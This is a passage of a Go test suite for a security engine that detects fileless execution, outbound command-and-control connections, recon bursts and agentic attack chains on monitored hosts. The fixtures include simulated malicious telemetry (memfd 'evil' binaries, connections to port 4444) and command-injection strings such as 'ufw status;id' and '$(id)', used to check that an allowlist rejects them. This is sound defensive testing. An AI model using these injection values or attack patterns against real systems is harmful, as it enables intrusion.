	engine.mu.Unlock()
	if entriesLen != maxDedupIDsPerHost {
		t.Fatalf("entries at cap = %d, want %d", entriesLen, maxDedupIDsPerHost)
	}
	if orderLen > 2*maxDedupIDsPerHost {
		t.Fatalf("dedup order length = %d, want <= %d", orderLen, 2*maxDedupIDsPerHost)
	}
	if hasFirst {
		t.Fatal("oldest dedup id was not evicted at capacity")
	}
	if !hasLast {
		t.Fatal("newest dedup id missing at capacity")
	}

	origScope := dh
	// Advance continuously in small steps across 3+ TTLs so the host scope is never evicted and FIFO compaction is exercised.
	cur := base
	for step := 1; step <= 3200; step++ {
		cur = cur.Add(time.Second)
		for j := 0; j < 20; j++ {
			add(fmt.Sprintf("cont-%04d-%02d", step, j), cur)
		}
	}
	engine.mu.Lock()
	dh = engine.dedup[scope]
	if dh == nil {
		engine.mu.Unlock()
		t.Fatal("dedup scope missing during continuous multi-TTL traffic")
	}
	if dh != origScope {
		engine.mu.Unlock()
		t.Fatal("continuous multi-TTL test unexpectedly evicted scope instead of exercising compaction")
	}
	entriesLen, orderLen = len(dh.entries), len(dh.order)
	_, hasOldA := dh.entries["a-00000"]
	_, hasNewest := dh.entries["cont-3200-19"]
	engine.mu.Unlock()
	if entriesLen > maxDedupIDsPerHost {
		t.Fatalf("entries after continuous multi-TTL traffic = %d, want <= %d", entriesLen, maxDedupIDsPerHost)
	}
	if orderLen > 2*maxDedupIDsPerHost {
		t.Fatalf("dedup order slice grew unbounded without compaction: len=%d, want <= %d", orderLen, 2*maxDedupIDsPerHost)
	}
	if hasOldA || !hasNewest {
		t.Fatalf("continuous multi-TTL state wrong: oldA=%v newest=%v", hasOldA, hasNewest)
	}

	idleDedup := scopedHostKey("ws", "idle-dedup")
	idlePending := scopedHostKey("ws", "idle-pending")
	engine.mu.Lock()
	engine.addDedupLocked(idleDedup, "idle-evt", cur)
	engine.mu.Unlock()
	pendingTx := engine.BeginRuntimeBatch("ws", "idle-pending", cur)
	pendingTx.CommitAfterLogAppend(map[string][]models.Finding{"pending-evt": {behavioralTestFinding("fnd-idle")}})
	period2 := cur
	late := period2.Add(dedupTTL + time.Minute)
	dedupTrigger := engine.BeginRuntimeBatch("ws", "trigger-dedup", late)
	if dedupTrigger.IsCommittedDuplicate("missing") {
		t.Fatal("missing event reported duplicate")
	}
	engine.mu.RLock()
	_, dedupIdleStill := engine.dedup[idleDedup]
	_, pendingIdleStill := engine.pending[idlePending]
	engine.mu.RUnlock()
	if dedupIdleStill || pendingIdleStill {
		t.Fatalf("dedup-path sweep left idle scopes: dedup=%v pending=%v", dedupIdleStill, pendingIdleStill)
	}

	idleDedup2 := scopedHostKey("ws", "idle-dedup-2")
	idlePending2 := scopedHostKey("ws", "idle-pending-2")
	engine.mu.Lock()
	engine.addDedupLocked(idleDedup2, "idle-evt-2", late)
	engine.mu.Unlock()
	pendingTx2 := engine.BeginRuntimeBatch("ws", "idle-pending-2", late)
	pendingTx2.CommitAfterLogAppend(map[string][]models.Finding{"pending-evt-2": {behavioralTestFinding("fnd-idle-2")}})
	later := late.Add(dedupTTL + time.Minute)
	pendingTrigger := engine.BeginRuntimeBatch("ws", "trigger-pending", later)
	if _, ok := pendingTrigger.GetPendingFindings("missing"); ok {
		t.Fatal("missing pending event found")
	}
	engine.mu.RLock()
	_, dedupIdle2Still := engine.dedup[idleDedup2]
	_, pendingIdle2Still := engine.pending[idlePending2]
	engine.mu.RUnlock()
	if dedupIdle2Still || pendingIdle2Still {
		t.Fatalf("pending-path sweep left idle scopes: dedup=%v pending=%v", dedupIdle2Still, pendingIdle2Still)
	}
}

func TestBehavioralSummaryCleanCorpusNegative(t *testing.T) {
	base := time.Date(2026, 2, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	var alerts []BehavioralAlert
	for i := 0; i < 15; i++ {
		at := base.Add(time.Duration(i) * 4 * time.Second)
		evt := behavioralExec("h-script", 1000, "python3", at)
		evt.Args = "python3 /home/ci/run.py --status open"
		alerts = append(alerts, engine.ObserveRuntime("h-script", evt, nil, nil, at)...)
	}
	for i, probe := range []string{"env", "find", "id", "ps", "ss"} {
		at := base.Add(time.Duration(i) * time.Second)
		evt := behavioralExec("h-admin", 0, probe, at)
		alerts = append(alerts, engine.ObserveRuntime("h-admin", evt, nil, nil, at)...)
	}
	cleanEvents := []models.RuntimeEvent{
		{Kind: models.RuntimeKindNetConnect, HostID: "h-java", UID: 1000, Comm: "java", Exe: "/usr/bin/java", DestIP: "185.220.101.47", DestPort: 4444, Timestamp: base},
		{Kind: models.RuntimeKindExec, HostID: "h-runc", UID: 0, Comm: "runc", Exe: "/memfd:runc_cloned:/proc/self/exe", Timestamp: base},
		{Kind: models.RuntimeKindExec, HostID: "h-busybox", UID: 1000, Comm: "sh", Exe: "/bin/busybox", Args: "sh -c true", Timestamp: base},
		{Kind: models.RuntimeKindNetConnect, HostID: "h-dev", UID: 1000, Comm: "node", Exe: "/usr/bin/node", DestIP: "185.220.101.47", DestPort: 3333, Timestamp: base},
		{Kind: models.RuntimeKindNetConnect, HostID: "h-dev2", UID: 1000, Comm: "python3", Exe: "/usr/bin/python3", DestIP: "185.220.101.47", DestPort: 5555, Timestamp: base},
	}
	for _, evt := range cleanEvents {
		alerts = append(alerts, engine.ObserveRuntime(evt.HostID, evt, nil, nil, evt.Timestamp)...)
	}
	if len(alerts) != 0 {
		t.Fatalf("clean corpus produced behavioral alerts: %+v", alerts)
	}
}

func behavioralTestFinding(id string) models.Finding {
	return models.Finding{
		ID:          id,
		WorkspaceID: behavioralTestWorkspace,
		HostID:      "host-1",
		Fingerprint: "fp-" + id,
		RuleID:      RuleMemfdExec,
		Severity:    models.SeverityCritical,
		Title:       "Fileless or shared-memory binary execution",
		Evidence:    map[string]any{"nested": map[string]any{"key": "value"}, "list": []string{"a", "b"}},
		FirstSeenAt: time.Date(2026, 2, 1, 0, 0, 0, 0, time.UTC),
	}
}

func TestBehavioralBatchTransactionLifecycle(t *testing.T) {
	base := time.Date(2026, 2, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	evt := models.RuntimeEvent{Kind: models.RuntimeKindExec, HostID: "host-1", Timestamp: base, Comm: "evil", Exe: "/memfd:evil"}
	tx := engine.BeginRuntimeBatch(behavioralTestWorkspace, "host-1", base)
	if tx.draft != nil {
		t.Fatal("BeginRuntimeBatch eagerly allocated draft")
	}
	if tx.IsCommittedDuplicate("evt-1") {
		t.Fatal("fresh event reported duplicate")
	}
	alerts := tx.ObserveRuntime(evt, nil, nil, base)
	if len(alerts) != 0 || tx.draft == nil {
		t.Fatalf("draft observe alerts=%+v draft=%v", alerts, tx.draft)
	}
	engine.mu.RLock()
	_, published := engine.hosts["host-1"]
	engine.mu.RUnlock()
	if published {
		t.Fatal("draft published before commit")
	}
	tx.MarkBatchSeen("evt-1")
	if !tx.IsCommittedDuplicate("evt-1") {
		t.Fatal("batch seen event not reported duplicate")
	}
	finding := behavioralTestFinding("fnd-1")
	tx.CommitAfterLogAppend(map[string][]models.Finding{"evt-1": {finding}})
	engine.mu.RLock()
	host := engine.hosts["host-1"]
	engine.mu.RUnlock()
	if host == nil {
		t.Fatal("committed host missing")
	}
	host.mu.Lock()
	_, hasStage := host.stages[StageFilelessExec]
	host.mu.Unlock()
	if !hasStage {
		t.Error("committed draft stage missing")
	}
	pending, ok := tx.GetPendingFindings("evt-1")
	if !ok || len(pending.Findings) != 1 || pending.Findings[0].ID != "fnd-1" || !pending.StoredAt.Equal(base) {
		t.Fatalf("pending = %+v ok=%v", pending, ok)
	}
	pending.Findings[0].Evidence["nested"].(map[string]any)["key"] = "mutated"
	pending.Findings[0].Evidence["list"].([]string)[0] = "mutated"
	pendingAgain, ok := tx.GetPendingFindings("evt-1")
	if !ok {
		t.Fatal("pending disappeared after mutation")
	}
	if pendingAgain.Findings[0].Evidence["nested"].(map[string]any)["key"] != "value" || pendingAgain.Findings[0].Evidence["list"].([]string)[0] != "a" {
		t.Error("pending findings were not deep copied")
	}
	if cleanCheck := engine.BeginRuntimeBatch(behavioralTestWorkspace, "host-1", base.Add(time.Second)); cleanCheck.IsCommittedDuplicate("evt-1") {
		t.Fatal("pending event already marked committed duplicate")
	}
	tx.CommitFindingsPersisted([]string{"evt-1"})
	next := engine.BeginRuntimeBatch(behavioralTestWorkspace, "host-1", base.Add(time.Second))
	if !next.IsCommittedDuplicate("evt-1") {
		t.Fatal("persisted event not reported duplicate")
	}
	if _, ok := next.GetPendingFindings("evt-1"); ok {
		t.Fatal("pending findings remain after persistence commit")
	}

	second := models.RuntimeEvent{Kind: models.RuntimeKindExec, HostID: "host-1", Timestamp: base.Add(2 * time.Second), Comm: "beacon", RuleID: RuleSuspiciousOutbound}
	tx2 := engine.BeginRuntimeBatch(behavioralTestWorkspace, "host-1", base.Add(2*time.Second))
	tx2.ObserveRuntime(second, nil, nil, base.Add(2*time.Second))
	tx2.CommitAfterLogAppend(map[string][]models.Finding{"evt-2": nil})
	if !engine.BeginRuntimeBatch(behavioralTestWorkspace, "host-1", base.Add(3*time.Second)).IsCommittedDuplicate("evt-2") {
		t.Fatal("zero finding fresh event not committed to dedup")
	}
}

func TestBehavioralBatchRollbackAndPendingRetry(t *testing.T) {
	base := time.Date(2026, 2, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()

	fresh := models.RuntimeEvent{Kind: models.RuntimeKindExec, HostID: "host-1", Timestamp: base, Comm: "evil", Exe: "/memfd:evil"}
	clean := NewBehavioralEngine()
	rb := clean.BeginRuntimeBatch(behavioralTestWorkspace, "host-1", base)
	rb.ObserveRuntime(fresh, nil, nil, base)
	rb.MarkBatchSeen("evt-rollback")
	rb.Rollback()
	clean.mu.RLock()
	_, exists := clean.hosts["host-1"]
	_, hasDedup := clean.dedup[scopedHostKey(behavioralTestWorkspace, "host-1")]
	_, hasPending := clean.pending[scopedHostKey(behavioralTestWorkspace, "host-1")]
	clean.mu.RUnlock()
	if exists || hasDedup || hasPending || len(rb.batchSeen) != 0 {
		t.Fatalf("rollback mutated state: host=%v dedup=%v pending=%v", exists, hasDedup, hasPending)
	}
	cleanTx := clean.BeginRuntimeBatch(behavioralTestWorkspace, "host-1", base)
	if cleanTx.IsCommittedDuplicate("evt-rollback") {
		t.Fatal("rolled back event marked duplicate")
	}
	cleanTx.ObserveRuntime(fresh, nil, nil, base)
	cleanTx.CommitAfterLogAppend(map[string][]models.Finding{"evt-rollback": {behavioralTestFinding("fnd-rb")}})
	cleanTx.CommitFindingsPersisted([]string{"evt-rollback"})
	if _, ok := cleanTx.GetPendingFindings("evt-rollback"); ok {
		t.Fatal("rollback retry pending not cleaned")
	}

	// Failed UpsertFindings retry past the 5m behavioral window uses pending.
	tx1 := engine.BeginRuntimeBatch(behavioralTestWorkspace, "host-1", base)
	tx1.ObserveRuntime(fresh, nil, nil, base)
	tx1.CommitAfterLogAppend(map[string][]models.Finding{"evt-retry": {behavioralTestFinding("fnd-retry")}})
	retryAt := base.Add(6 * time.Minute)
	tx2 := engine.BeginRuntimeBatch(behavioralTestWorkspace, "host-1", retryAt)
	if tx2.IsCommittedDuplicate("evt-retry") {
		t.Fatal("pending retry event reported committed duplicate")
	}
	pending, ok := tx2.GetPendingFindings("evt-retry")
	if !ok || len(pending.Findings) != 1 || pending.Findings[0].ID != "fnd-retry" || pending.Findings[0].Fingerprint != "fp-fnd-retry" {
		t.Fatalf("pending retry findings = %+v ok=%v", pending, ok)
	}
	if _, ok := pending.Findings[0].Evidence["nested"].(map[string]any); !ok {
		t.Errorf("pending evidence not preserved: %#v", pending.Findings[0].Evidence)
	}
	tx2.CommitAfterLogAppend(nil)
	engine.mu.RLock()
	host := engine.hosts["host-1"]
	obsCount := 0
	if host != nil {
		host.mu.Lock()
		for _, c := range host.stages[StageFilelessExec].contributors {
			if c.obsID != 0 {
				obsCount++
			}
		}
		host.mu.Unlock()
	}
	engine.mu.RUnlock()
	if obsCount != 1 {
		t.Fatalf("pending retry mutated behavioral state: contributors=%d", obsCount)
	}
	tx2.CommitFindingsPersisted([]string{"evt-retry"})
	tx3 := engine.BeginRuntimeBatch(behavioralTestWorkspace, "host-1", retryAt.Add(time.Second))
	if !tx3.IsCommittedDuplicate("evt-retry") {
		t.Fatal("retried event not deduped after persistence commit")
	}
	if _, ok := tx3.GetPendingFindings("evt-retry"); ok {
		t.Fatal("retried pending not deleted")
	}
	// Pending TTL expiry.
	tx4 := engine.BeginRuntimeBatch(behavioralTestWorkspace, "host-1", retryAt.Add(2*time.Minute))
	tx4.ObserveRuntime(models.RuntimeEvent{Kind: models.RuntimeKindExec, HostID: "host-1", Timestamp: retryAt.Add(2 * time.Minute), Comm: "beacon", RuleID: RuleSuspiciousOutbound}, nil, nil, retryAt.Add(2*time.Minute))
	tx4.CommitAfterLogAppend(map[string][]models.Finding{"evt-ttl": {behavioralTestFinding("fnd-ttl")}})
	expiredAt := retryAt.Add(2*time.Minute + dedupTTL + time.Second)
	tx5 := engine.BeginRuntimeBatch(behavioralTestWorkspace, "host-1", expiredAt)
	if _, ok := tx5.GetPendingFindings("evt-ttl"); ok {
		t.Fatal("pending findings did not expire at TTL")
	}
	if tx5.IsCommittedDuplicate("evt-ttl") {
		t.Fatal("expired pending event marked duplicate")
	}
}

func TestBehavioralBatchWorkspaceIsolationAndAuthMerge(t *testing.T) {
	base := time.Date(2026, 2, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	evtA := models.RuntimeEvent{Kind: models.RuntimeKindExec, HostID: "host-1", Timestamp: base, Comm: "evil", Exe: "/memfd:evil"}
	txA := engine.BeginRuntimeBatch("wsA", "host-1", base)
	txA.ObserveRuntime(evtA, nil, nil, base)
	txA.CommitAfterLogAppend(map[string][]models.Finding{"evt-A": {behavioralTestFinding("fnd-A")}})
	txA.CommitFindingsPersisted([]string{"evt-A"})

	txB := engine.BeginRuntimeBatch("wsB", "host-1", base.Add(time.Second))
	if txB.IsCommittedDuplicate("evt-A") {
		t.Fatal("dedup leaked across workspaces")
	}
	if _, ok := txB.GetPendingFindings("evt-A"); ok {
		t.Fatal("pending leaked across workspaces")
	}
	evtB := models.RuntimeEvent{Kind: models.RuntimeKindExec, HostID: "host-1", Timestamp: base.Add(time.Second), Comm: "beacon", RuleID: RuleSuspiciousOutbound}
	txB.ObserveRuntime(evtB, nil, nil, base.Add(time.Second))
	txB.CommitAfterLogAppend(map[string][]models.Finding{"evt-B": {behavioralTestFinding("fnd-B")}})
	engine.mu.RLock()
	host := engine.hosts["host-1"]
	engine.mu.RUnlock()
	host.mu.Lock()
	ws := host.workspaceID
	_, oldStage := host.stages[StageFilelessExec]
	_, newStage := host.stages[StageOutboundC2]
	host.mu.Unlock()
	if ws != "wsB" || oldStage || !newStage {
		t.Fatalf("workspace isolation failed: ws=%q old=%v new=%v", ws, oldStage, newStage)
	}
	txB.CommitFindingsPersisted([]string{"evt-B"})
	engine.mu.RLock()
	scopeA := engine.dedup[scopedHostKey("wsA", "host-1")]
	scopeB := engine.dedup[scopedHostKey("wsB", "host-1")]
	engine.mu.RUnlock()
	if scopeA == nil || scopeB == nil {
		t.Fatal("scoped dedup entries missing")
	}
	if _, ok := scopeA.entries["evt-A"]; !ok {
		t.Error("workspace A dedup lost")
	}
	if _, ok := scopeB.entries["evt-A"]; ok {
		t.Error("workspace A dedup leaked into workspace B")
	}

	mergeEngine := NewBehavioralEngine()
	mergeEvt := models.RuntimeEvent{Kind: models.RuntimeKindExec, HostID: "host-1", Timestamp: base, Comm: "beacon", RuleID: RuleSuspiciousOutbound}
	mergeTx := mergeEngine.BeginRuntimeBatch("ws1", "host-1", base)
	mergeTx.ObserveRuntime(mergeEvt, nil, nil, base)
	if alerts := mergeEngine.ObserveAuthBurstScoped("ws1", "host-1", "host-1.test", "1.2.3.4", 5, base); len(alerts) != 0 {
		t.Fatalf("auth burst alone alerted: %+v", alerts)
	}
	mergeEngine.mu.RLock()
	oldLive := mergeEngine.hosts["host-1"]
	mergeEngine.mu.RUnlock()
	mergeTx.CommitAfterLogAppend(nil)
	if oldLive == nil || !oldLive.evicted.Load() {
		t.Error("old live host not evicted on commit")
	}
	mergeEngine.mu.RLock()
	published := mergeEngine.hosts["host-1"]
	mergeEngine.mu.RUnlock()
	published.mu.Lock()
	_, outbound := published.stages[StageOutboundC2]
	auth, hasAuth := published.stages[StageAuthBurst]
	published.mu.Unlock()
	if !outbound || !hasAuth || len(auth.contributors) == 0 {
		t.Fatalf("concurrent auth burst not merged: outbound=%v auth=%+v", outbound, auth)
	}
	if auth.contributors[0].obsID <= mergeTx.baseObsID {
		t.Errorf("merged auth obsID = %d, base = %d", auth.contributors[0].obsID, mergeTx.baseObsID)
	}

	mismatchEngine := NewBehavioralEngine()
	if alerts := mismatchEngine.ObserveAuthBurstScoped("wsA", "host-1", "host-1.test", "1.2.3.4", 5, base); len(alerts) != 0 {
		t.Fatalf("auth burst alerted: %+v", alerts)
	}
	mismatchTx := mismatchEngine.BeginRuntimeBatch("wsB", "host-1", base.Add(time.Second))
	mismatchTx.ObserveRuntime(models.RuntimeEvent{Kind: models.RuntimeKindExec, HostID: "host-1", Timestamp: base.Add(time.Second), Comm: "beacon", RuleID: RuleSuspiciousOutbound}, nil, nil, base.Add(time.Second))
	mismatchEngine.ObserveAuthBurstScoped("wsA", "host-1", "host-1.test", "1.2.3.4", 5, base.Add(time.Second))
	mismatchTx.CommitAfterLogAppend(nil)
	mismatchEngine.mu.RLock()
	host = mismatchEngine.hosts["host-1"]
	mismatchEngine.mu.RUnlock()
	host.mu.Lock()
	_, leakedAuth := host.stages[StageAuthBurst]
	_, hasOutbound := host.stages[StageOutboundC2]
	ws = host.workspaceID
	host.mu.Unlock()
	if ws != "wsB" || leakedAuth || !hasOutbound {
		t.Fatalf("workspace mismatch merge failed: ws=%q leakedAuth=%v outbound=%v", ws, leakedAuth, hasOutbound)
	}
}

func TestBehavioralCommitAuthMergePreservesMaxClocks(t *testing.T) {
	base := time.Date(2026, 2, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	seed := models.RuntimeEvent{Kind: models.RuntimeKindExec, HostID: "host-1", Timestamp: base, Comm: "beacon", RuleID: RuleSuspiciousOutbound}
	engine.ObserveRuntime("host-1", seed, nil, nil, base)

	tx := engine.BeginRuntimeBatch("ws1", "host-1", base.Add(time.Second))
	txEvt := models.RuntimeEvent{Kind: models.RuntimeKindExec, HostID: "host-1", Timestamp: base.Add(time.Second), Comm: "ls", Args: "ls -la"}
	if alerts := tx.ObserveRuntime(txEvt, nil, nil, base.Add(time.Second)); len(alerts) != 0 {
		t.Fatalf("unexpected draft alert: %+v", alerts)
	}
	liveAt := base.Add(5 * time.Second)
	alerts := engine.ObserveAuthBurstScoped("ws1", "host-1", "host-1.test", "1.2.3.4", 5, liveAt)
	chain := false
	for _, alert := range alerts {
		if alert.Match.RuleID == RuleAgenticAttackChain {
			chain = true
		}
	}
	if !chain {
		t.Fatalf("live auth burst did not emit chain alert: %+v", alerts)
	}
	engine.mu.RLock()
	oldLive := engine.hosts["host-1"]
	engine.mu.RUnlock()
	tx.CommitAfterLogAppend(nil)
	engine.mu.RLock()
	published := engine.hosts["host-1"]
	engine.mu.RUnlock()
	if oldLive == nil || published == nil || published == oldLive {
		t.Fatal("draft was not published")
	}
	if !oldLive.evicted.Load() {
		t.Fatal("old live host was not evicted")
	}
	published.mu.Lock()
	lastChain := published.lastChainAlert
	lastPrune := published.lastPruneRef
	lastSeen := published.lastSeen
	_, hasAuth := published.stages[StageAuthBurst]
	_, hasOutbound := published.stages[StageOutboundC2]
	published.mu.Unlock()
	lastSeenUnix := published.lastSeenUnix.Load()
	if !lastChain.Equal(liveAt) {
		t.Fatalf("lastChainAlert = %v, want %v", lastChain, liveAt)
	}
	if !lastPrune.Equal(liveAt) {
		t.Fatalf("lastPruneRef = %v, want %v", lastPrune, liveAt)
	}
	if !lastSeen.Equal(liveAt) {
		t.Fatalf("lastSeen = %v, want %v", lastSeen, liveAt)
	}
	if lastSeenUnix != liveAt.UnixNano() {
		t.Fatalf("lastSeenUnix = %d, want %d", lastSeenUnix, liveAt.UnixNano())
	}
	if !hasAuth || !hasOutbound {
		t.Fatalf("merged stages missing: auth=%v outbound=%v", hasAuth, hasOutbound)
	}
	if alerts := engine.ObserveAuthBurstScoped("ws1", "host-1", "host-1.test", "1.2.3.4", 6, liveAt.Add(2*time.Second)); len(alerts) != 0 {
		t.Fatalf("chain cooldown regressed after commit: %+v", alerts)
	}
}

func TestBehavioralAuthBurstScopedWorkspaceResetAndResetHost(t *testing.T) {
	base := time.Date(2026, 2, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	engine.ObserveAuthBurstScoped("wsA", "host-1", "host-1.test", "1.2.3.4", 5, base)
	engine.mu.RLock()
	host := engine.hosts["host-1"]
	engine.mu.RUnlock()
	host.mu.Lock()
	ws := host.workspaceID
	_, hasAuth := host.stages[StageAuthBurst]
	host.mu.Unlock()
	if ws != "wsA" || !hasAuth {
		t.Fatalf("scoped auth burst state ws=%q auth=%v", ws, hasAuth)
	}
	engine.ObserveRuntime("host-1", models.RuntimeEvent{Kind: models.RuntimeKindExec, HostID: "host-1", Timestamp: base.Add(time.Second), Comm: "evil", Exe: "/memfd:evil"}, nil, nil, base.Add(time.Second))
	engine.ObserveAuthBurstScoped("wsB", "host-1", "host-1.test", "1.2.3.4", 7, base.Add(2*time.Second))
	host.mu.Lock()
	ws = host.workspaceID
	_, hasOldFileless := host.stages[StageFilelessExec]
	auth := host.stages[StageAuthBurst]
	host.mu.Unlock()
	if ws != "wsB" || hasOldFileless || len(host.stages) != 1 || auth.detail != "src_ip=1.2.3.4 failed=7" {
		t.Fatalf("workspace reset failed: ws=%q oldFileless=%v detail=%q", ws, hasOldFileless, auth.detail)
	}

	engine.ResetHost("host-1")
	engine.mu.RLock()
	_, still := engine.hosts["host-1"]
	engine.mu.RUnlock()
	if still || !host.evicted.Load() {
		t.Fatal("ResetHost did not invalidate behavioral host")
	}
	engine.ObserveRuntime("host-1", models.RuntimeEvent{Kind: models.RuntimeKindExec, HostID: "host-1", Timestamp: base.Add(3 * time.Second), Comm: "evil", Exe: "/memfd:evil"}, nil, nil, base.Add(3*time.Second))
	engine.mu.RLock()
	fresh := engine.hosts["host-1"]
	engine.mu.RUnlock()
	if fresh == nil || fresh == host {
		t.Fatal("host not recreated cleanly after ResetHost")
	}

	txA := engine.BeginRuntimeBatch("wsA", "host-ws-a", base.Add(4*time.Second))
	txA.MarkBatchSeen("evt-a-done")
	txA.MarkBatchSeen("evt-a-pend")
	txA.ObserveRuntime(models.RuntimeEvent{ID: "evt-a-done", Kind: models.RuntimeKindExec, HostID: "host-ws-a", Timestamp: base.Add(4 * time.Second), Comm: "evil", Exe: "/memfd:evil"}, nil, nil, base.Add(4*time.Second))
	txA.CommitAfterLogAppend(map[string][]models.Finding{"evt-a-pend": {{ID: "f1"}}})
	txA.CommitFindingsPersisted([]string{"evt-a-done"})

	txB := engine.BeginRuntimeBatch("wsB", "host-ws-b", base.Add(4*time.Second))
	txB.MarkBatchSeen("evt-b-done")
	txB.MarkBatchSeen("evt-b-pend")
	txB.ObserveRuntime(models.RuntimeEvent{ID: "evt-b-done", Kind: models.RuntimeKindExec, HostID: "host-ws-b", Timestamp: base.Add(4 * time.Second), Comm: "evil", Exe: "/memfd:evil"}, nil, nil, base.Add(4*time.Second))
	txB.CommitAfterLogAppend(map[string][]models.Finding{"evt-b-pend": {{ID: "f2"}}})
	txB.CommitFindingsPersisted([]string{"evt-b-done"})

	engine.ResetWorkspace("wsA")
	if engine.HasHost("host-ws-a") || !engine.HasHost("host-ws-b") {
		t.Fatalf("ResetWorkspace host state: a=%v b=%v", engine.HasHost("host-ws-a"), engine.HasHost("host-ws-b"))
	}
	if txCheck := engine.BeginRuntimeBatch("wsA", "host-ws-a", base.Add(5*time.Second)); txCheck.IsCommittedDuplicate("evt-a-done") {
		t.Fatal("ResetWorkspace left dedup entry for deleted workspace")
	} else if _, pending := txCheck.GetPendingFindings("evt-a-pend"); pending {
		t.Fatal("ResetWorkspace left pending entry for deleted workspace")
	}
	if txCheck := engine.BeginRuntimeBatch("wsB", "host-ws-b", base.Add(5*time.Second)); !txCheck.IsCommittedDuplicate("evt-b-done") {
		t.Fatal("ResetWorkspace cleared dedup entry for unrelated workspace")
	} else if _, pending := txCheck.GetPendingFindings("evt-b-pend"); !pending {
		t.Fatal("ResetWorkspace cleared pending entry for unrelated workspace")
	}
	engine.ResetHost("host-ws-b")
	if engine.HasHost("host-ws-b") {
		t.Fatal("ResetHost left host-ws-b tracked")
	}
	if txCheck := engine.BeginRuntimeBatch("wsB", "host-ws-b", base.Add(5*time.Second)); txCheck.IsCommittedDuplicate("evt-b-done") {
		t.Fatal("ResetHost left dedup entry for host-ws-b")
	} else if _, pending := txCheck.GetPendingFindings("evt-b-pend"); pending {
		t.Fatal("ResetHost left pending entry for host-ws-b")
	}
}

func TestSanitizeRuntimeEventID(t *testing.T) {
	if got := SanitizeRuntimeEventID("abc\x00def\nghi\x7f"); got != "abcdefghi" {
		t.Errorf("sanitized control id = %q", got)
	}
	if got := SanitizeRuntimeEventID(strings.Repeat("a", 200)); len(got) != maxRuntimeEventIDBytes {
		t.Errorf("bounded id length = %d, want %d", len(got), maxRuntimeEventIDBytes)
	}
	multibyte := strings.Repeat("é", 100)
	got := SanitizeRuntimeEventID(multibyte)
	if len(got) > maxRuntimeEventIDBytes || !utf8.ValidString(got) {
		t.Errorf("multibyte id len=%d valid=%v", len(got), utf8.ValidString(got))
	}
	threeByte := SanitizeRuntimeEventID(strings.Repeat("€", 43))
	if len(threeByte) > maxRuntimeEventIDBytes || !utf8.ValidString(threeByte) || len(threeByte) != 126 {
		t.Errorf("three byte id len=%d valid=%v", len(threeByte), utf8.ValidString(threeByte))
	}
	if got := SanitizeRuntimeEventID("\x00\x01\n"); got != "" {
		t.Errorf("control only id = %q", got)
	}
}

func TestBehavioralBoundedIdentityKeysDoNotCollideOnLongPrefixes(t *testing.T) {
	base := time.Date(2026, 4, 2, 0, 0, 0, 0, time.UTC)

	t.Run("long benign local script targets stay distinct", func(t *testing.T) {
		engine := NewBehavioralEngine()
		prefix := "/opt/" + strings.Repeat("segment/", 35)
		scriptA := prefix + "job_alpha.py"
		scriptB := prefix + "job_beta.py"
		var alerts []BehavioralAlert
		for i := 0; i < 8; i++ {
			at := base.Add(time.Duration(i) * time.Second)
			script := scriptA
			if i%2 == 1 {
				script = scriptB
			}
			evt := models.RuntimeEvent{
				Kind:      models.RuntimeKindExec,
				HostID:    "host-long-script",
				Timestamp: at,
				UID:       1000,
				Comm:      "python3",
				Exe:       "/usr/bin/python3",
				Args:      "python3 " + script,
			}
			alerts = append(alerts, engine.ObserveRuntime("host-long-script", evt, nil, nil, at)...)
		}
		if _, ok := alertByRule(alerts, RuleAgenticExploitLoop); !ok {
			t.Fatalf("distinct long script targets collapsed into uniform target: %+v", alerts)
		}
	})

	t.Run("long container IDs stay isolated in 5m summary sessions", func(t *testing.T) {
		engine := NewBehavioralEngine()
		prefix := strings.Repeat("a", 80)
		cidA := prefix + "-workload-1"
		cidB := prefix + "-workload-2"
		probesA := []string{"whoami", "id", "uname", "ip"}
		probesB := []string{"ifconfig", "ss", "netstat", "find"}
		var alerts []BehavioralAlert
		for i := 0; i < 4; i++ {
			at := base.Add(time.Duration(i*35) * time.Second)
			evtA := behavioralExec("host-long-cid", 1000, probesA[i], at)
			evtA.ContainerID = cidA
			alerts = append(alerts, engine.ObserveRuntime("host-long-cid", evtA, nil, nil, at)...)
			evtB := behavioralExec("host-long-cid", 1000, probesB[i], at.Add(time.Second))
			evtB.ContainerID = cidB
			alerts = append(alerts, engine.ObserveRuntime("host-long-cid", evtB, nil, nil, at.Add(time.Second))...)
		}
		if _, ok := alertByRule(alerts, RuleAgenticReconBurst); ok {
			t.Fatalf("distinct long container IDs merged into one summary session: %+v", alerts)
		}
	})
}

func TestBehavioralUFWCollectorChild(t *testing.T) {
	const self = 4242
	base := models.RuntimeEvent{Kind: models.RuntimeKindExec, PPID: self, Comm: "ufw", Exe: "/usr/bin/python3.12", Args: "/usr/bin/python3 /usr/sbin/ufw status verbose"}
	for _, args := range []string{base.Args, "python3 /sbin/ufw status", "python3.12 /usr/sbin/ufw status numbered"} {
		evt := base
		evt.Args = args
		if !isAgentCollectorChild(&evt, self) || classifySensorEvent(&evt, self, nil) != sensorActionDrop {
			t.Errorf("missed collector %q", args)
		}
	}
	for _, args := range []string{"", "python3 -c pass", "python3 /usr/sbin/ufw disable", "python3 /tmp/ufw status", "/tmp/python3 /sbin/ufw status",
		"python3 /usr/sbin/ufw status;id", "python3 /sbin/ufw status verbose extra", "python3 /sbin/ufw status\n", base.Args + truncatedCmdlineMarker,
		"/usr/bin/../bin/python3 /sbin/ufw status", "sh /sbin/ufw status", "python3 /sbin/ufw status $(id)"} {
		evt := base
		evt.Args = args
		if isAgentCollectorChild(&evt, self) {
			t.Errorf("ignored unexpected collector arguments %q", args)
		}
	}
	if isAgentCollectorChild(&base, self+1) {
		t.Fatal("ignored Python child of unrelated process")
	}
	base.Exe = "/tmp/python3"
	if isAgentCollectorChild(&base, self) {
		t.Fatal("ignored untrusted interpreter")
	}
}

func TestBehavioralExploitLoopExcludesLoopback(t *testing.T) {
	for _, ip := range []string{"127.0.0.53", "127.42.1.2", "::1", "::ffff:127.0.0.42", "10.0.0.5", "8.8.8.8"} {
		evt := models.RuntimeEvent{Kind: models.RuntimeKindNetConnect, Comm: "python3", DestIP: ip, DestPort: 53}
		want := ""
		if ip == "10.0.0.5" || ip == "8.8.8.8" {
